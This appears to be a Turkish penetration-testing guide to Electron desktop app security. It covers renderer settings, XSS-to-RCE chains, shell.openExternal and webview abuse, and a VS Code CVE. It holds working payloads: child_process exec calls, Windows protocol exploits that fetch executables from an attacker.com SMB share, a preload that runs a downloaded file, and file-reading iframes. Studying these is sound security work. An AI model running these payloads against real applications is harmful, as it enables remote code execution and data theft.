# <span class="translation-source-anchor" id="electron-desktop-apps"></span>Electron Masaüstü Uygulamaları

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction"></span>Giriş

Electron, ayrıcalıklı bir **Node.js** ana sürecini **Chromium** renderer süreçleriyle birleştirir. Electron bir web tarayıcısı değildir: uygulama kodu, dosya sistemi ve shell erişimi gibi yetenekleri bilerek kullanıma açabilir. Bu nedenle, güvenilmeyen içeriği yüklemek, sıradan bir web sitesine göre daha sıkı sınırlar tasarlanmasını gerektirir.<sup>[[21]](#references)</sup>

Electron uygulama kodu genellikle bir `.asar` arşivinde paketlenir. Kaynak kodu incelemeden önce arşivi çıkarın:

```bash
npx asar extract app.asar destfolder #Extract everything
npx asar extract-file app.asar main.js #Extract just a file
```

Uygulamanın `package.json` dosyası ana giriş noktasını belirtir. Bu dosya genellikle renderer pencereleri oluşturur ve güvenlik açısından hassas `webPreferences` ayarlarını belirler.

```json
{
  "name": "standard-notes",
  "main": "./app/index.js",
```

Electron’da iki temel süreç türü vardır:

- Ana Süreç (NodeJS’ye tam erişimi vardır)
- Renderer Süreci (güvenlik nedeniyle NodeJS’ye erişimi kısıtlı olmalıdır)

![Electron Masaüstü Uygulamaları - Giriş: Renderer Süreci (güvenlik nedeniyle NodeJS’ye erişimi kısıtlı olmalıdır)](<../../images/image (182).png>)

Bir **renderer süreci**, bir dosya yükleyen tarayıcı penceresidir:<sup>[[3]](#references)</sup>

```javascript
const { BrowserWindow } = require("electron")
let win = new BrowserWindow()

//Open Renderer Process
win.loadURL(`file://path/to/index.html`)
```

**Ana süreç**, genellikle bir `BrowserWindow` oluştururken her renderer sürecini yapılandırır. Güvenli ayarlar, renderer sürecinin ele geçirilmesinin yerel kod yürütmeye dönüşme olasılığını azaltır; ancak güvenilmeyen içeriği kendiliğinden güvenli hâle getirmez.<sup>[[21]](#references)[[22]](#references)</sup>

En azından şu renderer tercihlerini inceleyin:<sup>[[22]](#references)</sup>

- **`nodeIntegration`** varsayılan olarak `false` değerindedir. Etkinleştirilmesi, renderer JavaScript koduna Node.js API'lerine erişim sağlar ve ayrıca o renderer'ın sandbox'ını devre dışı bırakır.
- **`contextIsolation`** varsayılan olarak `true` değerindedir. Sayfanın JavaScript bağlamını, preload betiklerinin ve Electron'un iç bileşenlerinin kullandığı bağlamdan ayırır.
- **`preload`** için varsayılan bir yol yoktur. Yapılandırılmış bir preload betiği, sayfa betiklerinden önce çalışır ve `contextBridge` aracılığıyla kapsamı dar tutulmuş API'leri kullanıma sunabilir.
- **`sandbox`**, Electron 20'den beri varsayılan olarak `true` değerindedir. Renderer'ın işletim sistemi kaynaklarına erişimini kısıtlar; `nodeIntegration: true` olarak ayarlanması sandbox'ı devre dışı bırakır.
- **`nodeIntegrationInWorker`** varsayılan olarak `false` değerindedir ve Web Worker'lardaki Node.js entegrasyonunu kontrol eder.
- **`nodeIntegrationInSubFrames`** varsayılan olarak `false` değerindedir.
  - **`nodeIntegration`** **etkinse**, bu, bir Electron uygulamasında **iframe'ler içinde yüklenen** web sayfalarında **Node.js API'lerinin** kullanılmasına izin verir.
  - **`nodeIntegration`** **devre dışıysa**, preload betikleri iframe içinde yüklenir

Yapılandırma örneği:

```javascript
const mainWindowOptions = {
  title: "Discord",
  backgroundColor: getBackgroundColor(),
  width: DEFAULT_WIDTH,
  height: DEFAULT_HEIGHT,
  minWidth: MIN_WIDTH,
  minHeight: MIN_HEIGHT,
  transparent: false,
  frame: false,
  resizable: true,
  show: isVisible,
  webPreferences: {
    blinkFeatures: "EnumerateDevices,AudioOutputDevices",
    nodeIntegration: false,
    contextIsolation: false,
    sandbox: false,
    nodeIntegrationInSubFrames: false,
    preload: _path2.default.join(__dirname, "mainScreenPreload.js"),
    nativeWindowOpen: true,
    enableRemoteModule: false,
    spellcheck: true,
  },
}
```

[Buradan](https://7as.es/electron/nodeIntegration_rce.txt) alınan bazı **RCE payload'ları**:<sup>[[7]](#references)</sup>

```html
Example Payloads (Windows):
<img
  src="x"
  onerror="alert(require('child_process').execSync('calc').toString());" />

Example Payloads (Linux & MacOS):
<img
  src="x"
  onerror="alert(require('child_process').execSync('gnome-calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('id').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('ls -l').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('uname -a').toString());" />
```

### <span class="translation-source-anchor" id="popup-handling-in-embedded-previews"></span>Gömülü önizlemelerde açılır pencere yönetimi

Bir Electron uygulaması betik çalıştırılabilen HTML içeriğini gömüp `window.open` işlevini yalnızca önizlemede yamaladığında, yeni oluşturulan bir alt çerçeve hâlâ değiştirilmemiş bir açılır pencere API’sine erişim sağlayabilir. Bildirilen ChatGPT Classic istemcisinde bu çağrı, kullanıcı etkileşimi olmadan bir açılır pencere açtı. Bu durum istemciye özgüydü ve önizleme daha sonra düzeltildi. Sandbox ön koşulları ve örnek için [alt çerçeve açılır pencere tekniğine](../../pentesting-web/xss-cross-site-scripting/iframes-in-xss-and-csp.md#child-frame-popup-api-bypasses-a-patched-wrapper) bakın.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="capture-traffic"></span>Trafiği yakalama

start-main yapılandırmasını değiştirin ve aşağıdaki gibi bir proxy kullanımını ekleyin:

```javascript
"start-main": "electron ./dist/main/main.js --proxy-server=127.0.0.1:8080 --ignore-certificateerrors",
```

## <span class="translation-source-anchor" id="static-asar-to-native-boundary-tracing-with-rea"></span>REA ile statik ASAR-yerel kod sınırı izleme

**REA**, JavaScript başlatma kodunu çalıştırmadan bir ASAR dosyasını veya çıkarılmış uygulama dizinini okuyabilir. Uygulama grafiği; paket giriş noktalarını, paketlenmiş modülleri, `BrowserWindow` ve preload ayarlarını, `contextBridge` üyelerini, IPC kayıtlarını, yerel eklenti isteklerini ve kaynak haritası kimliklerini kaydeder. Bu, renderer'a sunulan bir yeteneğin ayrıcalıklı bir ana süreç işleyicisine kadar izlenmesi için bir başlangıç noktası sağlar.<sup>[[23]](#references)[[24]](#references)</sup>

```bash
rea analyze-javascript-application /absolute/path/to/app.asar --json > application-evidence.json
```

Birebir bir özellik dizgesi için, Evidence kaydının tamamını `application` olarak iletin ve seed değerini hedefte gözlemlenen bir değerle değiştirin:<sup>[[25]](#references)</sup>

```bash
node --input-type=module -e '
import { readFileSync, writeFileSync } from "node:fs";
const application = JSON.parse(readFileSync("application-evidence.json", "utf8"));
writeFileSync("trace-input.json", JSON.stringify({
  application, seed: { kind: "string", value: "search-result" }, direction: "both"
}));'
rea trace-application-feature ./trace-input.json --json
```

Aynı `trace_application_feature` iş akışı, gözlemlenen bir API üyesini, IPC kanalını veya modülü başlangıç noktası olarak da kabul eder. Ortaya çıkan handler yolunu, doğrulama adaylarını ve native koda aktarımı, döndürülen kaynak konumlarıyla karşılaştırın. Renderer tarafındaki bir `invoke`, yalnızca aynı birebir literal kanaldaki tek bir benzersiz `ipcMain.handle`/`handleOnce` adayıyla eşleşir; `send` de benzer şekilde tek bir benzersiz `ipcMain.on`/`once`/`addListener` adayı gerektirir. Dinamik veya yinelenen handler'lar çözümlenmemiş olarak kalır. İstenen bir `.node` üyesi, doğrulanmış bir native export değildir; bu sonuca varmadan önce eşleşen Hopper/Ghidra Evidence'ın aynı artifact digest değerine sahip olması gerekir. Statik erişilebilirlik de yolun çalıştırıldığını kanıtlamaz.<sup>[[24]](#references)[[25]](#references)</sup>

Renderer ile main process arasındaki güven sınırı ve handler doğrulaması için bkz. [IPC aracılığıyla Electron contextIsolation RCE](electron-contextisolation-rce-via-ipc.md).

Sağlayıcıya bağlı native incelemenin sonraki adımları için bkz. [Tersine Mühendislik Araçları ve Temel Yöntemler](../../reversing/reversing-tools-basic-methods/#evidence-backed-native-investigation-with-rea).

## <span class="translation-source-anchor" id="electron-auto-update-attack-surface"></span>Electron otomatik güncelleme saldırı yüzeyi

Sürüm akışının bütünlüğü, önceki sürüme dönüş, imzalı kanal karmaşası ve staging dosyası TOCTOU için bkz. [Electron otomatik güncelleme güven sınırları](electron-auto-update-trust-boundaries.md).

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Electron Yerel Kod Enjeksiyonu

Yüklü bir uygulamaya yerel yazma veya enstrümantasyon erişiminiz varsa ASAR/main-process ve V8 snapshot yollarının yanı sıra işletim sistemine özgü bağlantılar için bkz. [Electron yerel kod enjeksiyonu ve snapshot kurcalama](electron-local-code-injection-and-snapshot-tampering.md).

## RCE: XSS + nodeIntegration

**nodeIntegration**, **on** olarak ayarlanmışsa bir web sayfasının JavaScript kodu, yalnızca `require()` çağırarak Node.js özelliklerini kolayca kullanabilir. Örneğin, Windows'ta calc uygulamasını çalıştırmanın yolu şöyledir:

```html
<script>
  require("child_process").exec("calc")
  // or
  top.require("child_process").exec("open /System/Applications/Calculator.app")
</script>
```

<figure><img src="../../images/image (1110).png" alt=""><figcaption></figcaption></figure>

## RCE: preload

Bu ayarda belirtilen betik, renderer'daki diğer betiklerden ö**nce yüklenir**; bu nedenle **Node API'lerine sınırsız erişimi vardır**:

```javascript
new BrowserWindow{
  webPreferences: {
    nodeIntegration: false,
    preload: _path2.default.join(__dirname, 'perload.js'),
  }
});
```

Bu nedenle, betik Node özelliklerini sayfalara aktarabilir:

```javascript:preload.js
typeof require === "function"
window.runCalc = function () {
  require("child_process").exec("calc")
}
```

```html:index.html
<body>
  <script>
    typeof require === "undefined"
    runCalc()
  </script>
</body>
```

> [!NOTE] > **`contextIsolation` açıksa bu işe yaramaz**

## RCE: XSS + contextIsolation

_**contextIsolation**_, **web sayfası betikleri ile Electron'ın dahili JavaScript kodu arasında ayrı bağlamlar** oluşturarak bu kodların JavaScript yürütmelerinin birbirini etkilemesini önler. Bu, RCE olasılığını ortadan kaldırmak için gerekli bir özelliktir.

Bağlamlar yalıtılmamışsa bir saldırgan şunları yapabilir:

1. **Renderer içinde rastgele JavaScript çalıştırabilir** (XSS veya harici sitelere yönlendirme)
2. Preload kodunda veya Electron'ın dahili kodunda kullanılan **yerleşik metodu kendi fonksiyonuyla değiştirebilir**
3. **Değiştirilmiş fonksiyonun** kullanılmasını **tetikleyebilir**
4. RCE?

Yerleşik metotların değiştirilebileceği 2 yer vardır: Preload kodu veya Electron'ın dahili kodu:


{{#ref}}
electron-contextisolation-rce-via-preload-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-electron-internal-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-ipc.md
{{#endref}}

### <span class="translation-source-anchor" id="bypass-click-event"></span>Tıklama olayını atlatma

Bir bağlantıya tıkladığınızda uygulanan kısıtlamalar varsa normal sol tıklama yerine **orta tıklama yaparak** bunları atlatabilirsiniz

```javascript
window.addEventListener('click', (e) => {
```

## <span class="translation-source-anchor" id="rce-via-shellopenexternal"></span>shell.openExternal aracılığıyla RCE

Bu örnekler hakkında daha fazla bilgi için [https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8) ve [https://benjamin-altpeter.de/shell-openexternal-dangers/](https://benjamin-altpeter.de/shell-openexternal-dangers/) adreslerine bakın<sup>[[8]](#references)[[9]](#references)</sup>

Bir Electron masaüstü uygulaması dağıtırken `nodeIntegration` ve `contextIsolation` ayarlarının doğru yapılandırıldığından emin olmak çok önemlidir. Bu ayarlar etkin olduğunda, preload scriptlerini veya ana süreçten Electron'un yerel kodunu hedef alan **istemci tarafında uzaktan kod yürütmenin (RCE)** etkili biçimde engellendiği bilinmektedir.

Bir kullanıcı bağlantılarla etkileşime girdiğinde veya yeni pencereler açtığında, uygulamanın güvenliği ve işlevselliği açısından kritik öneme sahip belirli olay dinleyicileri tetiklenir:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {}
webContents.on("will-navigate", function (event, url) {}
```

Bu dinleyiciler, kendi **iş mantığını** uygulamak için **masaüstü uygulaması tarafından geçersiz kılınır**. Uygulama, gidilen bağlantının uygulama içinde mi yoksa harici bir web tarayıcısında mı açılması gerektiğini değerlendirir. Bu karar genellikle `openInternally` adlı bir işlev aracılığıyla verilir. Bu işlev `false` döndürürse bağlantının `shell.openExternal` işlevi kullanılarak harici olarak açılması gerektiği anlamına gelir.

**Basitleştirilmiş bir sözde kod örneği:**

![https://miro.medium.com/max/1400/1*iqX26DMEr9RF7nMC1ANMAA.png](<../../images/image (261).png>)

![https://miro.medium.com/max/1400/1*ZfgVwT3X1V_UfjcKaAccag.png](<../../images/image (963).png>)

Electron JS güvenliği için en iyi uygulamalar, çeşitli protokoller aracılığıyla RCE'ye yol açabileceğinden `openExternal` işleviyle güvenilmeyen içeriklerin kabul edilmemesini önerir. İşletim sistemleri, RCE'yi tetikleyebilecek farklı protokolleri destekler. Bu konuyla ilgili ayrıntılı örnekler ve daha fazla açıklama için, bu güvenlik açığından yararlanabilen Windows protokolü örneklerini içeren [bu kaynağa](https://positive.security/blog/url-open-rce#windows-10-19042) başvurulabilir.<sup>[[10]](#references)</sup>

macos'ta `openExternal` işlevi, `shell.openExternal('file:///System/Applications/Calculator.app')` örneğinde olduğu gibi rastgele komutlar yürütmek için kötüye kullanılabilir.

**Windows protokolü istismarlarına örnekler:**

```html
<script>
  window.open(
    "ms-msdt:id%20PCWDiagnostic%20%2Fmoreoptions%20false%20%2Fskip%20true%20%2Fparam%20IT_BrowseForFile%3D%22%5Cattacker.comsmb_sharemalicious_executable.exe%22%20%2Fparam%20IT_SelectProgram%3D%22NotListed%22%20%2Fparam%20IT_AutoTroubleshoot%3D%22ts_AUTO%22"
  )
</script>

<script>
  window.open(
    "search-ms:query=malicious_executable.exe&crumb=location:%5C%5Cattacker.com%5Csmb_share%5Ctools&displayname=Important%20update"
  )
</script>

<script>
  window.open(
    "ms-officecmd:%7B%22id%22:3,%22LocalProviders.LaunchOfficeAppForResult%22:%7B%22details%22:%7B%22appId%22:5,%22name%22:%22Teams%22,%22discovered%22:%7B%22command%22:%22teams.exe%22,%22uri%22:%22msteams%22%7D%7D,%22filename%22:%22a:/b/%2520--disable-gpu-sandbox%2520--gpu-launcher=%22C:%5CWindows%5CSystem32%5Ccmd%2520/c%2520ping%252016843009%2520&&%2520%22%22%7D%7D"
  )
</script>
```

## <span class="translation-source-anchor" id="rce-webviewtag--vulnerable-preload-ipc--shellopenexternal"></span>RCE: webviewTag + savunmasız preload IPC + shell.openExternal

Bu güvenlik açığı **[bu raporda](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)** bulunabilir.<sup>[[11]](#references)</sup>

**webviewTag**, **renderer process** içinde **NodeJS** kullanımına olanak tanıyan **kullanımdan kaldırılmış bir özelliktir**. Aşağıdaki gibi preload bağlamında bir script yüklenmesine izin verdiği için devre dışı bırakılmalıdır:

```xml
<webview src="https://example.com/" preload="file://malicious.example/test.js"></webview>
```

Dolayısıyla, rastgele bir sayfa yüklemeyi başaran bir saldırgan, bu etiketi kullanarak **rastgele bir preload betiği yükleyebilir**.

Ardından bu preload betiği, RCE elde etmek için **`shell.openExternal`** çağıran **güvenlik açığı içeren bir IPC hizmetini (`skype-new-window`)** çağırmak amacıyla kötüye kullanıldı:

```javascript
(async() => {
    const { ipcRenderer } = require("electron");
    await ipcRenderer.invoke("skype-new-window", "https://example.com/EXECUTABLE_PATH");
    setTimeout(async () => {
        const username = process.execPath.match(/C:\\Users\\([^\\]+)/);
        await ipcRenderer.invoke("skype-new-window", `file:///C:/Users/${username[1]}/Downloads/EXECUTABLE_NAME`);
    }, 5000);
})();
```

## <span class="translation-source-anchor" id="reading-internal-files-xss--contextisolation"></span>Dahili Dosyaları Okuma: XSS + contextIsolation

**`contextIsolation` ayarının devre dışı bırakılması, yerel dosyaları okumak ve dışarı sızdırmak için `<iframe>` etiketlerine benzer `<webview>` etiketlerinin kullanılmasını sağlar**. Verilen bir örnek, dahili dosyaların içeriğini okumak için bu güvenlik açığından nasıl yararlanılacağını göstermektedir:<sup>[[2]](#references)</sup>

![RCE: webviewTag + güvenlik açığı bulunan preload IPC + shell.openExternal - Dahili Dosyaları Okuma: XSS + contextIsolation: contextIsolation ayarının devre dışı bırakılması, etiketlerin, şuna benzer şekilde, ... için kullanılmasını sağlar](<../../images/1 u1jdRYuWAEVwJmf_F2ttJg (1).png>)

Ayrıca, **dahili bir dosyayı okumak** için başka bir yöntem paylaşılmakta ve bir Electron masaüstü uygulamasındaki kritik bir yerel dosya okuma güvenlik açığı vurgulanmaktadır. Bu yöntem, uygulamayı istismar etmek ve verileri dışarı sızdırmak için bir betik enjekte etmeyi içerir:

```html
<br /><br /><br /><br />
<h1>
  pwn<br />
  <iframe onload="j()" src="/etc/hosts">xssxsxxsxs</iframe>
  <script type="text/javascript">
    function j() {
      alert(
        "pwned contents of /etc/hosts :\n\n " +
          frames[0].document.body.innerText
      )
    }
  </script>
</h1>
```

## <span class="translation-source-anchor" id="rce-xss--old-chromium"></span>**RCE: XSS + Eski Chromium**

Uygulamayla birlikte gelen **Chromium** sürümü eskiyse ve bilinen güvenlik açıkları varsa, bu açıkları istismar ederek XSS'i RCE'ye dönüştürmek mümkün olabilir.<sup>[[20]](#references)</sup>\
Bu **inceleme yazısında** bir örnek görebilirsiniz: [https://blog.electrovolt.io/posts/discord-rce/](https://blog.electrovolt.io/posts/discord-rce/)<sup>[[12]](#references)</sup>

## <span class="translation-source-anchor" id="xss-phishing-via-internal-url-regex-bypass"></span>**Dahili URL regex atlatması yoluyla XSS ile kimlik avı**

XSS bulursanız ancak **RCE tetikleyemez veya dahili dosyaları çalamazsanız**, yine de **kimlik avı yoluyla kimlik bilgilerini çalmayı** deneyebilirsiniz.<sup>[[1]](#references)</sup>

Öncelikle, yeni bir URL açıldığında ne olduğunu belirlemek için frontend kodunu inceleyin:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {} // opens the custom openInternally function (it is declared below)
webContents.on("will-navigate", function (event, url) {}                    // opens the custom openInternally function (it is declared below)
```

**`openInternally`** çağrısı, bir platform bağlantısının **masaüstü penceresinde** mi yoksa üçüncü taraf bir kaynağın sistem tarayıcısında mı açılacağını belirler.

Fonksiyonun URL izin listesi regex'i atlatılabiliyorsa (örneğin, ana makine adındaki noktalar kaçış karakteriyle belirtilmediği için) bir saldırgan XSS'ten yararlanarak saldırganın kontrolündeki altyapıda inandırıcı bir kimlik bilgisi istemi açabilir:

```html
<script>
  window.open("<http://subdomainagoogleq.com/index.html>")
</script>
```

## <span class="translation-source-anchor" id="file-protocol"></span>`file://` Protokolü

[Electron güvenlik kılavuzunda](https://www.electronjs.org/docs/latest/tutorial/security#18-avoid-usage-of-the-file-protocol-and-prefer-usage-of-custom-protocols) belirtildiği gibi, **`file://`** üzerinde çalışan sayfalar dosyalara geniş kapsamlı erişim elde eder. Dolayısıyla, **XSS kullanılarak kullanıcının makinesindeki herhangi bir dosya yüklenebilir**. Doğru tasarlanmış bir **özel protokol**, erişimi belirli bir dosya kümesiyle sınırlayabilir.<sup>[[21]](#references)</sup>

Masaüstü asistanı önizlemelerindeki worker bağlamına özgü farklı bir dosya kapsamı atlatması için [AI asistanı gömülü tarayıcı güven sınırları](../../AI/AI-Embedded-Browser-Trust-Boundaries.md#worker-context-bypass-of-a-local-previews-file-scope) bölümüne bakın.

## <span class="translation-source-anchor" id="remote-module"></span>Remote modülü

Electron Remote modülü, **renderer süreçlerinin main process API'lerine erişmesine** olanak tanıyarak bir Electron uygulaması içindeki iletişimi kolaylaştırır. Ancak bu modülün etkinleştirilmesi önemli güvenlik riskleri doğurur. Uygulamanın saldırı yüzeyini genişleterek siteler arası betik çalıştırma (XSS) saldırıları gibi güvenlik açıklarına karşı daha savunmasız hâle getirir.

> [!TIP]
> **remote** modülü, main process'teki bazı API'leri renderer süreçlerine açsa da yalnızca bu bileşenleri kötüye kullanarak RCE elde etmek kolay değildir. Ancak bileşenler hassas bilgileri açığa çıkarabilir.

> [!WARNING]
> Remote modülünü hâlâ kullanan birçok uygulama, bunu renderer sürecinde **NodeIntegration'ın etkinleştirilmesini gerektirecek** şekilde yapar; bu da **çok büyük bir güvenlik riskidir**.

Electron'un yerleşik `remote` modülü önce kullanımdan kaldırıldı, ardından tamamen kaldırıldı; bu modülün sunduğu modele hâlâ ihtiyaç duyan uygulamalar ayrı `@electron/remote` paketini kullanabilir. Güvenlik ve performans üzerindeki etkileri nedeniyle, güvenilmeyen renderer süreçlerine remote tarzı yetenekler sunmaktan kaçının.

`@electron/remote` kullanılırken modülün önce **main process içinde başlatılması** gerekir:

```javascript
const remoteMain = require('@electron/remote/main')
remoteMain.initialize()
[...]
function createMainWindow() {
  mainWindow = new BrowserWindow({
  [...]
  })
  remoteMain.enable(mainWindow.webContents)
```

Renderer işlemi daha sonra modüldeki nesneleri içe aktarabilir:

```javascript
import { dialog, getCurrentWindow } from '@electron/remote'
```

**[Blog yazısı](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)**, remote modülündeki **`app`** nesnesinin sunduğu bazı ilginç **işlevlere** işaret ediyor:<sup>[[6]](#references)</sup>

- **`app.relaunch([options])`**  
   - Mevcut örnekten **çıkarak** ve yeni bir örnek **başlatarak** uygulamayı **yeniden başlatır**. **Uygulama güncellemeleri** veya önemli **durum değişiklikleri** için kullanışlıdır.
- **`app.setAppLogsPath([path])`**  
   - **Uygulama günlüklerini** depolamak için bir dizin **tanımlar** veya **oluşturur**. Günlükler, **`app.getPath()`** veya **`app.setPath(pathName, newPath)`** kullanılarak **alınabilir** ya da **değiştirilebilir**.
- **`app.setAsDefaultProtocolClient(protocol[, path, args])`**  
   - Geçerli yürütülebilir dosyayı, belirtilen bir **protokol** için **varsayılan işleyici** olarak **kaydeder**. Gerekirse **özel bir yol** ve **argümanlar** sağlayabilirsiniz.
- **`app.setUserTasks(tasks)`**  
   - **Jump List** içindeki **Görevler kategorisine** (Windows'ta) görevler **ekler**. Her görev, uygulamanın nasıl **başlatılacağını** veya hangi **argümanların** iletileceğini kontrol edebilir.
- **`app.importCertificate(options, callback)`**  
   - Bir **PKCS#12 sertifikasını** sistemin **sertifika deposuna** **aktarır** (yalnızca Linux'ta). Sonucu işlemek için bir **callback** kullanılabilir.
- **`app.moveToApplicationsFolder([options])`**  
   - Uygulamayı **Applications klasörüne** **taşır** (macOS'te). Mac kullanıcıları için **standart bir kurulum** sağlanmasına yardımcı olur.
- **`app.setJumpList(categories)`**  
   - **Windows** üzerinde **özel bir Jump List** **ayarlar** veya **kaldırır**. Görevlerin kullanıcıya nasıl görüneceğini düzenlemek için **kategoriler** belirleyebilirsiniz.
- **`app.setLoginItemSettings(settings)`**  
   - **Oturum açıldığında** başlatılacak **yürütülebilir dosyaları** ve bunların **seçeneklerini** **yapılandırır** (yalnızca macOS ve Windows'ta).
  
Örnek:

```javascript
Native.app.relaunch({args: [], execPath: "/System/Applications/Calculator.app/Contents/MacOS/Calculator"});
Native.app.exit()
```

## <span class="translation-source-anchor" id="systempreferences-module"></span>systemPreferences modülü

Electron'da sistem tercihlerini okumak ve **sistem olaylarını yaymak** için kullanılan **birincil API**. **subscribeNotification**, **subscribeWorkspaceNotification**, **getUserDefault** ve **setUserDefault** gibi metotların tümü bu modülün **parçasıdır**.

**Örnek kullanım:**

```javascript
const { systemPreferences } = require('electron');

// Subscribe to a specific notification
systemPreferences.subscribeNotification('MyCustomNotification', (event, userInfo) => {
  console.log('Received custom notification:', userInfo);
});

// Get a user default key from macOS
const recentPlaces = systemPreferences.getUserDefault('NSNavRecentPlaces', 'array');
console.log('Recent Places:', recentPlaces);
```

### **subscribeNotification / subscribeWorkspaceNotification**

* NSDistributedNotificationCenter kullanarak **yerel macOS bildirimlerini** **dinler**.  
* **macOS Catalina’dan önce**, CFNotificationCenterAddObserver’a **nil** geçirerek **tüm** dağıtılmış bildirimleri izleyebilirdiniz.  
* **Catalina / Big Sur’dan sonra**, sandbox içindeki uygulamalar bildirimlere **ada göre** kaydolarak **birçok olaya** (örneğin **ekranın kilitlenmesi/kilidinin açılması**, **birimlerin bağlanması**, **ağ etkinliği** vb.) hâlâ **abone olabilir**.

### **getUserDefault / setUserDefault**

* macOS’te **uygulama** veya **genel** tercihlerini saklayan **NSUserDefaults** ile **etkileşim kurar**.
    
* **getUserDefault**, **son kullanılan dosyaların konumları** veya **kullanıcının coğrafi konumu** gibi hassas bilgileri **alabilir**.
    
* **setUserDefault**, bu tercihleri **değiştirebilir** ve bir uygulamanın **yapılandırmasını** etkileyebilir.
    
* **Eski Electron sürümlerinde** (v8.3.0 öncesinde), NSUserDefaults’un yalnızca **standart paketi** **erişilebilirdi**.

## Shell.showItemInFolder

Bu işlev, belirtilen dosyayı bir dosya yöneticisinde gösterir. Etkilenen platform ve sürümlerde bu etkileşim **dosyayı otomatik olarak çalıştırabilir**.

Daha fazla bilgi için [https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html) adresine bakın<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="content-security-policy"></span>İçerik Güvenliği Politikası

Electron uygulamalarında **XSS saldırılarını önlemek** için bir **İçerik Güvenliği Politikası (CSP)** bulunmalıdır. **CSP**, tarayıcıda **güvenilmeyen kodun** **çalıştırılmasını** **önlemeye** yardımcı olan bir **güvenlik standardıdır**.

Genellikle **`main.js`** dosyasında veya CSP’yi içeren bir **meta etiketi** aracılığıyla **`index.html`** şablonunda **yapılandırılır**.

Daha fazla bilgi için bkz.:


{{#ref}}
../../pentesting-web/content-security-policy-csp-bypass/README.md
{{#endref}}


## <span class="translation-source-anchor" id="rce-webview-csp--postmessage-trust--local-file-loading-vs-code-163"></span>RCE: Webview CSP + postMessage güveni + yerel dosya yükleme (VS Code 1.63)

Gerçek dünyadan bu saldırı zinciri Visual Studio Code 1.63’ü (CVE-2021-43908) etkiledi ve CSP, postMessage ve şema işleyicileri yanlış yapılandırıldığında bir webview içindeki Markdown kaynaklı tek bir XSS’nin nasıl tam RCE’ye dönüştürülebileceğini gösteriyor. Herkese açık PoC: https://github.com/Sudistark/vscode-rce-electrovolt<sup>[[13]](#references)</sup>

Saldırı zincirine genel bakış
- Webview CSP üzerinden ilk XSS: Oluşturulan CSP, `style-src 'self' 'unsafe-inline'` içeriyordu; bu da `vscode-webview://` bağlamında satır içi/stil tabanlı enjeksiyona izin veriyordu. Payload, hedef webview’in extensionId değerini dışarı sızdırmak için `/stealID` adresine bir istek gönderiyordu.
- Hedef webview URL’sini oluşturma: Sızdırılan ID kullanılarak `vscode-webview://<extensionId>/.../<publicUrl>` oluşturuluyordu.
- postMessage güveni üzerinden ikinci XSS: Dış webview, sıkı kaynak/tür kontrolleri olmadan `window.postMessage` çağrısına güveniyor ve saldırganın HTML’sini `allowScripts: true` ile yüklüyordu.
- Şema/yol yeniden yazımı üzerinden yerel dosya yükleme: Payload, `file:///...` adresini `vscode-file://vscode-app/...` olarak yeniden yazıyor ve zayıf yol doğrulamasından yararlanarak ayrıcalıklı bir yerel kaynağı yüklemek için `exploit.md` yerine `RCE.html` kullanıyordu.
- Node’un etkin olduğu bağlamda RCE: Yüklenen HTML, Node API’lerine erişebildiği bir bağlamda çalışarak işletim sistemi komutlarının yürütülmesini sağlıyordu.

Son bağlamdaki örnek RCE mekanizması
```js
// RCE.html (executed in a Node-enabled webview context)
require('child_process').exec('calc.exe');            // Windows
require('child_process').exec('/System/Applications/Calculator.app'); // macOS
```

postMessage güven sorunları hakkında ilgili okuma:

{{#ref}}
../../pentesting-web/postmessage-vulnerabilities/README.md
{{#endref}}

## <span class="translation-source-anchor" id="vs-code--githubdev-synthetic-webview-shortcuts--declarative-extension-command-bridges"></span>VS Code / github.dev: sentetik webview kısayolları + bildirimsel uzantı komutu köprüleri

Haziran 2026'da farklı bir VS Code webview güvenlik sınırını aşma türü ortaya çıktı: **notebook/önizleme webview'u içindeki güvenilmeyen JavaScript, ayrıcalıklı genel kısayolları taklit edebiliyordu**; çünkü webview'un preload kodu `keydown` verilerini ana workbench'e iletiyor, ana workbench de bunları gerçek kullanıcı girdisi olarak işliyordu.<sup>[[14]](#references)</sup>

Bu, proje tarafından kontrol edilen içeriğin ayrıcalıklı editör özelliklerine ulaştığı IDE güven sınırı saldırılarının daha geniş geçmişinin bir parçasıdır.<sup>[[19]](#references)</sup>

### <span class="translation-source-anchor" id="boundary-failure"></span>Güven sınırı ihlali

Çapraz kaynaklı/sandbox içinde çalışan bir webview, saldırganın kontrolündeki klavye alanlarını (`key`, `code`, `keyCode`, değiştirici tuşlar, `repeat`) ayrıcalıklı bir `postMessage`/mesaj portu köprüsüne **`event.isTrusted` değerini kontrol etmeden** kopyalarsa, webview içindeki JavaScript workbench kısayollarını şu yollarla çalıştırabilir:<sup>[[14]](#references)[[15]](#references)</sup>

```javascript
window.dispatchEvent(
  new KeyboardEvent("keydown", {
    key: "a",
    code: "KeyA",
    keyCode: 65,
    ctrlKey: true,
    shiftKey: true,
  })
)
```

Bu, özellikle tarayıcı **sentetik yazmayı engellediğinde** kullanışlıdır. Betiklerle oluşturulan tuş olayları genellikle **HTML `<input>` öğelerine rastgele metin yazamaz**, ancak `keydown` olayını doğrudan işleyen kısayolları yine de tetikler.

### <span class="translation-source-anchor" id="practical-abuse-patterns"></span>Pratik kötüye kullanım yöntemleri

- **Kısayak odaklı kullanıcı arayüzü kötüye kullanımı:** Komut yazmaya çalışmak yerine bildirim kabulü, palet gezinmesi, odaktaki düğmeyi etkinleştirme veya menüde gezinme gibi genel tuş atamalarını hedefleyin.
